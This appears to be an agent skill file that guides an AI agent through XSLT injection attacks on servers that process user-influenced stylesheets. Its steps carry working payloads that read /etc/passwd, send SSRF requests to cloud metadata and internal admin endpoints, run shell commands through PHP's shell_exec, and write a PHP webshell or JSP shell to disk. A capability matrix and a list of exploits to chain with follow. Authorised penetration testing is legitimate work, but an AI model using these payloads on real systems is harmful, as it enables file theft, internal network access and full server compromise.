---
name: xslt-injection
description: Exploit XSLT processor injection for file read, SSRF, and RCE. Use when target processes XML with user-influenced stylesheets — file upload, PDF generation, XML transformation endpoints.
---

# XSLT Injection

## Execution boundary

Use the agent's provided execution interfaces to implement this method in standard-library code, or use exposed browser, HTTP/DNS, socket, and file operations. Do not discover, install, or invoke host utilities or external security tools, including via subprocesses; do not call provider SDKs or capability-specific helper APIs. Target API requests and source/payload snippets describe the application being assessed. A missing named tool is not a blocker: implement its relevant logic directly. Only if an essential operation cannot be implemented with the available interfaces, identify that operation and explain what remains unverified.

User input reaches an XSLT stylesheet processed server-side. Capabilities depend on processor and version — fingerprint first, then escalate.

## Entry Points
- File upload accepting `.xsl`/`.xslt`
- Parameters controlling stylesheet selection or content
- XML processing with external stylesheet references
- PDF/document generation from XML input

## Step 1: Fingerprint Processor

```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
<xsl:template match="/">
Version: <xsl:value-of select="system-property('xsl:version')"/>
Vendor: <xsl:value-of select="system-property('xsl:vendor')"/>
<xsl:if test="system-property('xsl:product-name')">
Product: <xsl:value-of select="system-property('xsl:product-name')"/>
</xsl:if>
</xsl:template>
</xsl:stylesheet>
```

## Step 2: File Read (pick method by capability)

**`unparsed-text()` — XSLT 2.0+ (Saxon)**
```xml
<xsl:value-of select="unparsed-text('/etc/passwd', 'utf-8')"/>
```

**`document()` — XML resources, subject to resolver policy**
```xml
<xsl:value-of select="document('controlled-fixture.xml')"/>
```

`document()` expects XML; a non-XML file may trigger a parse error rather than disclose its contents. External-resource policy can block retrieval independently of syntax support.

**XXE entity — when DTD and external entity processing are enabled**
```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "/etc/passwd">]>
...
&xxe;
```

**PHP `file_get_contents` — when PHP namespace registered**
```xml
<xsl:value-of select="php:function('file_get_contents','/etc/passwd')"
  xmlns:php="http://php.net/xsl"/>
```

## Step 3: SSRF

```xml
<!-- Via xsl:include -->
<xsl:include href="http://169.254.169.254/latest/meta-data/"/>

<!-- Via document() -->
<xsl:value-of select="document('http://internal:8080/admin')"/>
```

For explicitly in-scope destinations, compare controlled resource retrievals and attribute errors to the relevant stage. Timing differences alone do not establish an open port or service.

## Step 4: RCE (PHP processors)

```xml
<xsl:value-of select="php:function('shell_exec','id')"
  xmlns:php="http://php.net/xsl"/>
```

PHP function exposure depends on the registered function allowlist and runtime policy. Do not infer command execution merely from the presence of the PHP namespace or string-based `assert` examples from older runtimes.

## Step 5: File Write

**XSLT 2.0+ `result-document`**
```xml
<xsl:result-document href="webshell.php">
<xsl:text>&lt;?php system($_GET['c']); ?&gt;</xsl:text>
</xsl:result-document>
```

**Xalan-J `redirect:write`**
```xml
<redirect:open file="shell.jsp"/>
<redirect:write file="shell.jsp">...</redirect:write>
```

The matrix describes language features, not enabled permissions. Confirm URI resolver policy, extension registration, output destinations, and the actual processor configuration before claiming a capability.

## Capability Matrix

| Technique | XSLT 1.0 | XSLT 2.0+ | Requires PHP |
|-----------|-----------|------------|--------------|
| `system-property()` fingerprint | Yes | Yes | No |
| `document()` file/SSRF | Yes | Yes | No |
| `unparsed-text()` file read | No | Yes | No |
| XXE entities | Yes | Yes | No |
| `php:function()` RCE | Yes | Yes | Yes |
| `result-document` write | No | Yes | No |
| `xsl:include` SSRF | Yes | Yes | No |

## Chain With
- blind-ssrf-chains (SSRF via document()/include to internal services)
- write-path-to-rce (file write → framework view resolution → RCE)

## Reference
- https://repository.root-me.org/Exploitation%20-%20Web/EN%20-%20Abusing%20XSLT%20for%20practical%20attacks%20-%20Arnaboldi%20-%20Blackhat%202015.pdf
